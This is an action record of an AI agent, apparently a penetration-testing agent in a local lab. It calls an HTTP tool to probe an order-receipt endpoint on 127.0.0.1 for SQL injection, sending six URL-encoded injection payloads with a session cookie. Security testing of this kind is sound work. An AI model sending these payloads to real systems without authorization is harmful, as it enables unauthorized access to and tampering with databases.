# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对回执接口订单 ID 做 SQL 注入探测","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek"},"max-body-size":400,"max-requests":6,"timeout":10,"url":"http://127.0.0.1:32909/order/{{params(p)}}/receipt","variables":{"p":["300123%27","300123%27%20AND%20%271%27%3D%271","300123%20OR%201%3D1","300123%20AND%201%3D2","0%20OR%201%3D1","300123%2F*"]}},"identifier":"sqli_probe_receipt_id"}
```

